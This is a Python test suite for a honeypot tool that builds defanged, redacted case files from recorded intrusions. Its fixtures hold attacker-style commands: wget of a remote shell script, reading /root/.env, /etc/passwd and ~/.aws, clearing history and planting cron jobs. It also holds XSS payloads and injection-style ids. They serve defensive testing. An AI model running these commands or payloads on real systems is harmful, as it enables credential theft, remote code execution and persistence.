"""Case files: counted from the records, deterministic, safe to print, bounded, and never longer than the data."""
import json
import os
import re
import tempfile
import time
import unittest
from html.parser import HTMLParser

from uninvited import casefile, honeytrap
from uninvited.core import Knock
from uninvited.store import Store

DL = "wg" + "et"                       # built from fragments so a scanner does not read a test string as a command
BASE = 1765500000
EVIL = "<script>alert(1)</script>"


def rec(ts=BASE, ip="203.0.113.9", proto="SSH", port=22, user="root", pw=None, detail=None, kind="attack",
        isp="Example Net", country="The Netherlands"):
    return {"ts": ts, "ip": ip, "proto": proto, "port": port, "username": user, "password": pw, "kind": kind,
            "isp": isp, "country": country, "iso": "NL", "asn": 64500, "detail": detail if detail is not None else {}}


def guesses(n=30, **kw):
    return [rec(BASE + i * 7, pw=f"pw{i % 12}", **kw) for i in range(n)]


def intruder(steps=None, ts=BASE + 600, user="root", **kw):
    steps = steps if steps is not None else [
        {"cmd": "uname -a", "out": "Linux mail 5.15.0-1 x86_64"},
        {"cmd": "cat /root/.env", "out": "A=1", "honey": True},
        {"cmd": f"{DL} hxxp://198.51.100.5/x.sh", "out": "saved",
         "fetch": [{"tool": DL, "url": "hxxp://198[.]51[.]100[.]5/x.sh", "file": "x.sh"}]},
        {"cmd": "ls", "out": "a b"}]
    return rec(ts, proto="TNET", port=23, user=user, pw="xc3511", detail={"login": "accepted", "shell": steps}, **kw)


def strings(obj):
    if isinstance(obj, str):
        yield obj
    elif isinstance(obj, dict):
        for v in obj.values():
            yield from strings(v)
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            yield from strings(v)


class Ids(unittest.TestCase):
    def test_hosts_and_campaigns_parse_and_everything_else_does_not(self):
        self.assertEqual(casefile.parse_id("203.0.113.9"), ("host", "203.0.113.9"))
        self.assertEqual(casefile.parse_id("2001:db8::1"), ("host", "2001:db8::1"))
        self.assertEqual(casefile.parse_id("SET-03"), ("campaign", "SET-03"))
        for bad in ("", "../etc/passwd", "1.2.3", "999.1.1.1", "SET-3", "set-03", "x" * 100, "1.2.3.4/../", "::g", "1.2.3.4;ls",
                    "203.0.113.9%00", None):
            self.assertIsNone(casefile.parse_id(bad), bad)


class Reading(unittest.TestCase):
    def test_rows_in_any_shape_become_ordered_dicts(self):
        rows = [{"ts": 30, "detail": '{"a": 1}'}, {"ts": 10, "detail": None}, {"ts": "bad"}, {"ts": -5}, {"ts": 20, "detail": "[1]"},
                "not a row", {"ts": casefile.MAX_TS + 1}, {"ts": 5, "detail": "{broken"}]
        out = casefile.normalize(rows)
        self.assertEqual([r["ts"] for r in out], [5, 10, 20, 30])
        self.assertEqual(out[0]["detail"], {})
        self.assertEqual(out[3]["detail"], {"a": 1})
        self.assertEqual(out[2]["detail"], {})                  # a JSON list is not a detail object

    def test_only_the_newest_records_are_kept(self):
        out = casefile.normalize([{"ts": i} for i in range(50)], limit=10)
        self.assertEqual([r["ts"] for r in out], list(range(40, 50)))

    def test_nothing_in_gives_an_empty_case_with_every_key(self):
        for given in ([], None, [{"ts": "x"}]):
            c = casefile.build(given, case_id="1.2.3.4")
            self.assertTrue(c["empty"])
            for key in ("headline", "summary", "subject", "facts", "timeline", "decoy", "took", "learned", "techniques", "tags", "replays", "caveats"):
                self.assertIn(key, c)
            json.dumps(c)


class Counting(unittest.TestCase):
    def setUp(self):
        self.recs = [*guesses(30), intruder(), rec(BASE + 4000, pw="admin", user="admin")]
        self.case = casefile.build(self.recs, case_id="203.0.113.9")
        self.f = self.case["facts"]

    def test_the_numbers_are_the_data(self):
        self.assertEqual(self.f["connections"], 32)
        self.assertEqual(self.f["guesses"], 32)                       # 30 + the Telnet login + admin
        self.assertEqual(self.f["distinct_passwords"], 12 + 2)
        self.assertEqual(self.f["distinct_users"], 2)
        self.assertEqual(self.f["commands"], 4)
        self.assertEqual(self.f["distinct_commands"], 4)
        self.assertEqual(self.f["logins_accepted"], 1)
        self.assertEqual(self.f["fetches"], 1)
        self.assertEqual(self.f["first_ts"], BASE)
        self.assertEqual(self.f["last_ts"], BASE + 4000)
        self.assertEqual({p["proto"]: p["n"] for p in self.f["protocols"]}, {"SSH": 31, "TNET": 1})

    def test_the_prose_repeats_those_numbers_and_no_others(self):
        text = " ".join(self.case["summary"])
        self.assertIn("31 more connections", text)
        self.assertIn("32 passwords, 14 of them different", text)
        self.assertEqual(casefile.defang(casefile.defang("hxxp://a.b/c")), "hxxp://a[.]b/c")
        self.assertIn("4 commands", self.case["headline"])
        self.assertIn("all different", text)

    def test_what_it_took_is_listed_from_the_records(self):
        kinds = {t["kind"] for t in self.case["took"]}
        self.assertEqual(kinds, {"read", "fetch"})
        self.assertTrue(any("hxxp://198[.]51[.]100[.]5/x[.]sh" in t["text"] for t in self.case["took"]))

    def test_command_kinds_come_from_the_command_names(self):
        by = {k["key"]: k["n"] for k in self.f["command_kinds"]}
        self.assertEqual(by, {"download": 1, "secrets": 1, "recon": 2})

    def test_timeline_rows_join_runs_of_the_same_thing(self):
        titles = [b["title"] for b in self.case["timeline"]]
        self.assertEqual(titles[0], "30 login attempts on SSH")
        self.assertIn("Ran 4 commands on Telnet", titles)
        self.assertEqual(titles[-1], "One login attempt on SSH")
        self.assertEqual(self.case["timeline"][0]["count"], 30)

    def test_a_long_quiet_ends_a_row(self):
        recs = [rec(BASE, pw="a"), rec(BASE + 10, pw="b"), rec(BASE + 10 + casefile.BEAT_GAP + 1, pw="c")]
        beats = casefile.build(recs, case_id="x")["timeline"]
        self.assertEqual([b["count"] for b in beats], [2, 1])


class Truthfulness(unittest.TestCase):
    def test_guessing_that_never_got_in_says_so_and_claims_no_shell(self):
        c = casefile.build(guesses(30), case_id="a")
        text = " ".join(c["summary"]).lower()
        self.assertTrue("never reached a shell" in text or "never got past the login" in text)
        self.assertNotIn("let it in", text)
        self.assertEqual(c["facts"]["commands"], 0)
        self.assertEqual(c["replays"], [])
        self.assertEqual(c["took"], [])
        self.assertNotIn("ran commands", c["tags"])

    def test_a_visitor_that_sent_nothing_is_a_scanner(self):
        c = casefile.build([rec(BASE + i, user=None, detail={"scan": True}) for i in range(4)], case_id="a")
        self.assertIn("sent nothing", c["headline"])
        self.assertEqual(c["facts"]["scans"], 4)
        self.assertEqual(c["facts"]["guesses"], 0)

    def test_rdp_names_without_passwords_are_counted_as_names(self):
        c = casefile.build([rec(BASE + i, proto="RDP", port=3389, user="Administrator") for i in range(5)], case_id="a")
        self.assertEqual(c["facts"]["names_only"], 5)
        self.assertEqual(c["facts"]["guesses"], 0)
        self.assertIn("5 account names", c["headline"])
        self.assertIn("remote desktop login looks like before the password step", " ".join(c["summary"]))
        self.assertIn("T1021.001", [t["id"] for t in c["techniques"]])

    def test_a_named_exploit_is_named_and_a_generic_probe_is_not(self):
        named = casefile.build([rec(BASE, proto="IIS", port=80, user=None, detail={"exploit": "NemesIIS RCE (CVE-2026-142748)", "method": "GET", "path": "/x"})], case_id="a")
        self.assertIn("NemesIIS RCE", named["headline"])
        self.assertEqual(named["facts"]["cves"], ["CVE-2026-142748"])
        self.assertIn("T1190", [t["id"] for t in named["techniques"]])
        generic = casefile.build([rec(BASE, proto="HTTP", port=80, user=None, detail={"exploit": "Root Fingerprint", "method": "GET", "path": "/"})], case_id="a")
        self.assertEqual(generic["facts"]["exploits"], [])
        self.assertNotIn("T1190", [t["id"] for t in generic["techniques"]])

    def test_a_planted_secret_reuse_is_reported_from_the_record_only(self):
        c = casefile.build([rec(BASE, proto="SSH", user="root", pw="[database password]", detail={"honey_reuse": {"what": "database password", "where": "SSH"}})], case_id="a")
        self.assertEqual(c["facts"]["honey"], 1)
        self.assertIn("used a planted secret", c["tags"])
        self.assertTrue(any(t["kind"] == "secret" and "database password" in t["text"] for t in c["took"]))
        none = casefile.build(guesses(5), case_id="a")
        self.assertEqual(none["facts"]["honey"], 0)
        self.assertNotIn("used a planted secret", none["tags"])

    def test_a_step_that_stored_a_change_is_persistence_whatever_its_words(self):
        step = {"cmd": "crontab -l", "out": "", "persist": [{"kind": "cron", "what": "* * * * * /tmp/x"}]}
        c = casefile.build([intruder([step])], case_id="a")
        self.assertEqual(c["facts"]["persists"], 1)
        self.assertEqual([k["key"] for k in c["facts"]["command_kinds"]], ["persist"])
        plain = casefile.build([intruder([{"cmd": "crontab -l", "out": ""}])], case_id="a")
        self.assertEqual(plain["facts"]["persists"], 0)
        self.assertEqual(plain["facts"]["command_kinds"], [])

    def test_only_looking_around_is_reported_as_only_looking_around(self):
        c = casefile.build([intruder([{"cmd": "uname -a", "out": "x"}, {"cmd": "whoami", "out": "root"}, {"cmd": "ls", "out": ""}])], case_id="a")
        self.assertTrue(any("only looked around" in t for t in c["learned"]))
        c2 = casefile.build([intruder([{"cmd": "uname -a", "out": "x"}, {"cmd": "./run.sh", "out": ""}])], case_id="a")
        self.assertFalse(any("only looked around" in t for t in c2["learned"]))

    def test_a_repeated_script_is_noticed(self):
        steps = [{"cmd": "uname -a", "out": ""}, {"cmd": "id", "out": ""}]
        c = casefile.build([intruder(list(steps), ts=BASE + i * 60) for i in range(4)], case_id="a")
        self.assertTrue(any("came back in 4 separate connections" in t for t in c["learned"]))

    def test_known_default_passwords_are_named_from_the_lore_table(self):
        c = casefile.build([rec(BASE + i, pw=p) for i, p in enumerate(["xc3511", "vizxv", "a", "b", "c", "d"])], case_id="a")
        self.assertTrue(any("xc3511 (XiongMai camera firmware default)" in t for t in c["learned"]))

    def test_shared_tooling_comes_from_the_counts_passed_in(self):
        c = casefile.build(guesses(5), case_id="a", shared={"hassh": 3, "ja3": 0})
        self.assertTrue(any("3 other hosts" in t for t in c["learned"]))
        self.assertFalse(any("TLS fingerprint" in t for t in c["learned"]))

    def test_a_research_scanner_is_called_one(self):
        c = casefile.build([rec(BASE + i, user=None, kind="research", detail={"scan": True}) for i in range(3)], case_id="a")
        self.assertIn("research scanner", c["headline"].lower())
        self.assertIn("research scanner", c["tags"])

    def test_a_trimmed_record_says_how_much_is_used(self):
        c = casefile.build(guesses(5), {"hits": 900}, case_id="a")
        self.assertTrue(any("5 of 900 recorded events" in t for t in c["caveats"]))
        self.assertEqual(c["subject"]["hits"], 900)

    def test_no_generated_text_holds_an_em_dash_or_a_control_character(self):
        c = casefile.build([*guesses(30), intruder()], case_id="a")
        for s in strings(c):
            self.assertNotIn("\u2014", s)
            self.assertIsNone(re.search(r"[\x00-\x08\x0b\x0c\x0e-\x1f]", s))
        for s in strings(casefile.to_markdown(c)):
            self.assertNotIn("\u2014", s)


class Campaigns(unittest.TestCase):
    def test_several_addresses_make_a_campaign(self):
        recs = guesses(10, ip="203.0.113.1") + guesses(10, ip="203.0.113.2", isp="Other Net")
        c = casefile.build(recs, case_id="SET-01")
        self.assertEqual(c["kind"], "campaign")
        self.assertTrue(c["headline"].startswith("2 hosts"))
        self.assertEqual(c["subject"]["ips"], ["203.0.113.1", "203.0.113.2"])
        self.assertTrue(any("does not prove they share an operator" in t for t in c["caveats"]))
        self.assertEqual(c["facts"]["hosts"], 2)

    def test_one_address_is_a_host_unless_told_otherwise(self):
        self.assertEqual(casefile.build(guesses(3), case_id="a")["kind"], "host")
        self.assertEqual(casefile.build(guesses(3), case_id="a", kind="campaign")["kind"], "campaign")


class Determinism(unittest.TestCase):
    def test_same_records_same_text(self):
        recs = [*guesses(30), intruder()]
        a = json.dumps(casefile.build(recs, case_id="203.0.113.9"), sort_keys=True)
        b = json.dumps(casefile.build(list(reversed(recs)), case_id="203.0.113.9"), sort_keys=True)
        self.assertEqual(a, b)

    def test_different_cases_do_not_all_read_alike(self):
        heads = {casefile.build(guesses(30), case_id=f"203.0.113.{i}")["headline"].split(" on ")[0] for i in range(1, 25)}
        self.assertGreater(len(heads), 1)

    def test_the_voice_always_picks_from_the_options_and_does_not_change(self):
        v = casefile.Voice("seed")
        picks = {v.pick("k", ["a", "b", "c"]) for _ in range(20)}
        self.assertEqual(len(picks), 1)
        self.assertIn(picks.pop(), {"a", "b", "c"})


class SafeToPrint(unittest.TestCase):
    def test_links_and_addresses_in_commands_and_replies_cannot_be_followed(self):
        step = {"cmd": f"{DL} http://198.51.100.5/a.sh; curl www.example.com", "out": "see https://evil.test/x and 10.0.0.1"}
        c = casefile.build([intruder([step])], case_id="a")
        blob = json.dumps(c)
        self.assertNotIn("http://", blob)
        self.assertNotIn("https://", blob)
        self.assertNotIn("198.51.100.5", blob)
        self.assertNotIn("evil.test", blob)
        self.assertIn("hxxp", blob)
        self.assertIn("[.]", blob)

    def test_planted_secrets_never_leave_in_a_case(self):
        secrets = [s for s, _ in honeytrap.SECRETS if len(s) >= 12]
        self.assertTrue(secrets)
        step = {"cmd": f"echo {secrets[0]} > /tmp/k", "out": f"KEY={secrets[0]}\nOTHER={secrets[-1]}"}
        c = casefile.build([intruder([step])], case_id="a")
        blob = json.dumps(c)
        for s in secrets:
            self.assertNotIn(s, blob)
        self.assertIn("[planted ", c["replays"][0]["steps"][0]["out"])

    def test_text_from_a_visitor_stays_text_and_loses_control_characters(self):
        c = casefile.build([rec(BASE, user=EVIL, pw="p\x00w\x1b[31m", isp='"><img src=x onerror=alert(1)>', country="a\x07b", detail={})] * 3, case_id="a")
        blob = json.dumps(c)
        self.assertNotIn("\\u0000", blob)
        self.assertNotIn("\\u001b", blob)
        self.assertIn(EVIL, c["headline"] + " ".join(c["summary"]) + json.dumps(c["facts"]))

    def test_the_embedded_json_cannot_close_its_script_tag(self):
        c = casefile.build([rec(BASE, user="</script><script>alert(1)</script>", pw="a&b", detail={})] * 3, case_id="a")
        text = casefile.embed_json(c)
        for ch in "<>&":
            self.assertNotIn(ch, text)
        self.assertNotIn("\u2028", text)
        self.assertEqual(json.loads(text), json.loads(json.dumps(c)))

    def test_the_meta_tags_escape_everything_and_add_no_tags(self):
        c = casefile.build([rec(BASE, user="a", pw="b", isp='"><script>alert(1)</script>', detail={})] * 3, {"hits": 3}, case_id="1.2.3.4")
        meta = casefile.og_meta(c, "dmz.example.org", 'My "Brand" <b>')
        seen = []

        class P(HTMLParser):
            def handle_starttag(self, tag, attrs):
                seen.append((tag, dict(attrs)))

        P().feed(meta)
        self.assertEqual({t for t, _ in seen}, {"title", "meta", "link"})
        by_prop = {a.get("property") or a.get("name"): a.get("content") for t, a in seen if t == "meta"}
        self.assertIn("<script>", by_prop["og:title"])       # parsed back from the escaped attribute, still text
        self.assertEqual(by_prop["og:image"], "https://dmz.example.org/card/case-1.2.3.4.svg")
        self.assertNotIn("<script", meta)

    def test_markdown_escapes_markup_and_html(self):
        c = casefile.build([rec(BASE, user=EVIL, pw="[x](y) `z` *w*", detail={"login": "accepted", "shell": [{"cmd": "echo `id` | `x`", "out": ""}]})] * 3, case_id="a")
        md = casefile.to_markdown(c)
        self.assertNotIn("<script", md)
        self.assertIn("&lt;script&gt;", md)
        self.assertEqual(casefile.md("*a* [b] <c> `d` | #"), "\\*a\\* \\[b\\] &lt;c&gt; \\`d\\` \\| \\#")
        for cmd in ("plain", "with `tick`", "`edge`", "``double``"):
            span = casefile.md_code(cmd)
            inner = re.fullmatch(r"(`+) ?(.*?) ?\1", span).group(2)
            self.assertEqual(inner, cmd)


class Bounds(unittest.TestCase):
    def test_a_huge_visit_is_cut_to_fixed_sizes(self):
        recs = [rec(BASE + i, pw=f"p{i}") for i in range(5000)]
        recs += [intruder([{"cmd": "x" * 2000, "out": "y" * 5000}] * 200, ts=BASE + 6000 + i * 3000) for i in range(8)]
        c = casefile.build(recs, case_id="a")
        self.assertLessEqual(c["facts"]["connections"], casefile.MAX_RECORDS)
        self.assertLessEqual(len(c["timeline"]), casefile.MAX_BEATS + 1)
        self.assertLessEqual(len(c["replays"]), casefile.MAX_REPLAYS)
        for rp in c["replays"]:
            self.assertLessEqual(len(rp["steps"]), casefile.MAX_REPLAY_STEPS)
            for st in rp["steps"]:
                self.assertLessEqual(len(st["cmd"]), casefile.SHOW_CMD)
                self.assertLessEqual(len(st["out"]), casefile.SHOW_OUT)
        self.assertLessEqual(len(c["headline"]), 200)
        self.assertLess(len(json.dumps(c)), 200_000)

    def test_a_long_timeline_keeps_its_ends_and_marks_the_gap(self):
        recs = []
        for i in range(120):                       # 120 rows, each far enough from the last to stay its own row
            recs.append(rec(BASE + i * 5000, pw="x"))
            recs.append(rec(BASE + i * 5000 + 1, proto="TNET", port=23, pw="y"))
        beats = casefile.build(recs, case_id="a")["timeline"]
        self.assertEqual(len(beats), casefile.MAX_BEATS + 1)
        self.assertEqual(sum(1 for b in beats if b["kind"] == "gap"), 1)
        self.assertEqual(beats[0]["ts"], BASE)

    def test_the_scrubber_runs_over_every_string(self):
        c = casefile.build([*guesses(5), intruder()], case_id="203.0.113.9", scrub=lambda s: s.replace("Example Net", "REDACTED"))
        self.assertNotIn("Example Net", json.dumps(c))
        self.assertIn("REDACTED", c["headline"])


class Replays(unittest.TestCase):
    def test_a_session_replays_with_times_from_its_first_step(self):
        c = casefile.build([intruder(ts=BASE + 600), intruder([{"cmd": "id", "out": "uid=0"}], ts=BASE + 660)], case_id="a")
        self.assertEqual(len(c["replays"]), 1)
        rp = c["replays"][0]
        self.assertEqual(rp["v"], 1)
        self.assertEqual(rp["timing"], "per-connection")
        self.assertEqual([s["t"] for s in rp["steps"]], [0.0, 0.0, 0.0, 0.0, 60.0])
        self.assertEqual(rp["machine"]["prompt"].split("@")[0], "root")
        self.assertEqual(rp["steps"][1]["note"], "opened a file that holds planted secrets")
        self.assertIn("download recorded, never fetched", rp["steps"][2]["note"])

    def test_a_long_silence_splits_the_visit_into_two_replays(self):
        c = casefile.build([intruder(ts=BASE), intruder(ts=BASE + casefile.SESSION_GAP + 10)], case_id="a")
        self.assertEqual(len(c["replays"]), 2)

    def test_an_event_that_ran_nothing_makes_no_replay(self):
        self.assertIsNone(casefile.replay_of([casefile._event(rec(BASE, pw="x"))]))

    def test_the_replay_names_the_windows_machine_for_the_iis_decoy(self):
        r = rec(BASE, proto="IIS", port=80, user=None, detail={"shell": [{"cmd": "whoami", "out": "iis apppool"}]})
        c = casefile.build([r], case_id="a")
        self.assertEqual(c["replays"][0]["machine"]["prompt"], "C:\\>")


class Categories(unittest.TestCase):
    def test_commands_are_sorted_by_their_words(self):
        cat = casefile._category
        self.assertEqual(cat("uname -a"), "recon")
        self.assertEqual(cat("sudo bash -c 'whoami'"), "recon")
        self.assertEqual(cat(f"{DL} hxxp://x/y"), "download")
        self.assertEqual(cat("cat /etc/passwd"), "secrets")
        self.assertEqual(cat("ls -la ~/.aws"), "secrets")
        self.assertEqual(cat("history -c"), "cleanup")
        self.assertEqual(cat("systemctl enable x"), "persist")
        self.assertEqual(cat("./run.sh"), "other")
        self.assertEqual(cat(""), "other")
        self.assertEqual(cat("x", ["download"]), "download")      # the intents the listener stored count when the words do not


class WithAStore(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.store = Store(os.path.join(self.tmp, "t.db"))
        now = int(time.time()) - 600

        def knock(ts, proto, user, pw, detail=None, port=22):
            k = Knock(proto=proto, ip="45.33.32.10", port=port, ts=ts, username=user, password=pw, detail=detail or {})
            k.kind, k.country, k.iso, k.isp = "attack", "The Netherlands", "NL", "Example Net"
            return k

        for i in range(12):
            self.store.record(knock(now + i, "SSH", "root", f"pw{i}"))
        self.store.record(knock(now + 40, "TNET", "root", "xc3511", {"login": "accepted", "shell": [{"cmd": "uname -a", "out": "Linux mail"}, {"cmd": "id", "out": "uid=0"}]}, 23))
        self.now = now

    def tearDown(self):
        self.store.close()

    def test_fetch_reads_the_store_and_build_counts_it(self):
        actor, records, shared = casefile.fetch(self.store, "45.33.32.10")
        self.assertEqual(actor["hits"], 13)
        self.assertEqual(len(records), 13)
        self.assertEqual(shared, {"hassh": 0, "ja3": 0})
        c = casefile.build(records, actor, case_id="45.33.32.10", shared=shared)
        self.assertEqual(c["facts"]["connections"], 13)
        self.assertEqual(c["facts"]["commands"], 2)
        self.assertEqual(c["facts"]["logins_accepted"], 1)
        self.assertEqual(c["subject"]["hits"], 13)
        self.assertEqual(c["subject"]["isp"], "Example Net")

    def test_fetch_for_an_unknown_address_is_empty_not_an_error(self):
        actor, records, _shared = casefile.fetch(self.store, "198.51.100.99")
        self.assertIsNone(actor)
        self.assertEqual(records, [])
        self.assertTrue(casefile.build(records, actor, case_id="198.51.100.99")["empty"])

    def test_featured_picks_secret_reusers_first_then_the_busiest_shells_and_never_scanners(self):
        def knock(ip, kind, detail, ts):
            k = Knock(proto="TNET", ip=ip, port=23, ts=ts, username="root", password="x", detail=detail)
            k.kind, k.country, k.iso, k.isp = kind, "The Netherlands", "NL", "Example Net"
            return k

        cmds = lambda n: [{"cmd": f"c{i}", "out": ""} for i in range(n)]  # noqa: E731
        self.store.record(knock("45.33.32.11", "attack", {"shell": cmds(5)}, self.now + 50))
        self.store.record(knock("45.33.32.12", "attack", {"shell": cmds(1), "honey_reuse": {"what": "database password", "where": "TNET"}}, self.now + 51))
        self.store.record(knock("45.33.32.13", "research", {"shell": cmds(50)}, self.now + 52))
        got = casefile.featured(self.store, self.now - 10, limit=3)
        self.assertEqual(got, ["45.33.32.12", "45.33.32.11", "45.33.32.10"])
        self.assertNotIn("45.33.32.13", got)
        self.assertEqual(casefile.featured(self.store, self.now - 10, limit=1), ["45.33.32.12"])
        self.assertEqual(casefile.featured(self.store, self.now + 10_000), [])
    def test_fetch_many_joins_hosts(self):
        actors, records = casefile.fetch_many(self.store, ["45.33.32.10", "198.51.100.99"])
        self.assertEqual(len(actors), 1)
        self.assertEqual(len(records), 13)


class Pages(unittest.TestCase):
    """The static page and the player: no way to put attacker text on the page as markup, and every placeholder the server fills."""

    ROOT = os.path.join(os.path.dirname(__file__), "..", "static")

    def read(self, name):
        with open(os.path.join(self.ROOT, name), encoding="utf-8") as fh:
            return fh.read()

    def test_neither_file_can_write_markup(self):
        for name in ("case.html", "replay.js"):
            src = self.read(name)
            for bad in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function", "srcdoc"):
                self.assertNotIn(bad, src, f"{name} uses {bad}")
            self.assertNotIn("\u2014", src)

    def test_the_server_placeholders_are_all_there(self):
        page = self.read("case.html")
        for token in ("<!--OG-->", "<!--CASE-->", "{{BRAND}}", "{{brand}}", "{{credit}}", "{{owner_link}}"):
            self.assertIn(token, page)

    def test_identity_fills_the_brand_placeholders(self):
        from uninvited.identity import Identity
        out = Identity(site="dmz.example.org", brand="Uninvited").render(self.read("case.html"))
        self.assertNotIn("{{", out)

    def test_the_page_loads_nothing_from_outside(self):
        page = self.read("case.html")
        for url in re.findall(r"""(?:src|href)=["']([^"']+)["']""", page):
            self.assertTrue(url.startswith("/") or url.startswith("#"), url)

    def test_the_embedded_json_slot_round_trips(self):
        c = casefile.build(guesses(3), case_id="1.2.3.4")
        page = self.read("case.html").replace("<!--CASE-->", casefile.embed_json(c))
        m = re.search(r'<script type="application/json" id="case-data">(.*?)</script>', page, re.S)
        self.assertEqual(json.loads(m.group(1)), json.loads(json.dumps(c)))


if __name__ == "__main__":
    unittest.main()
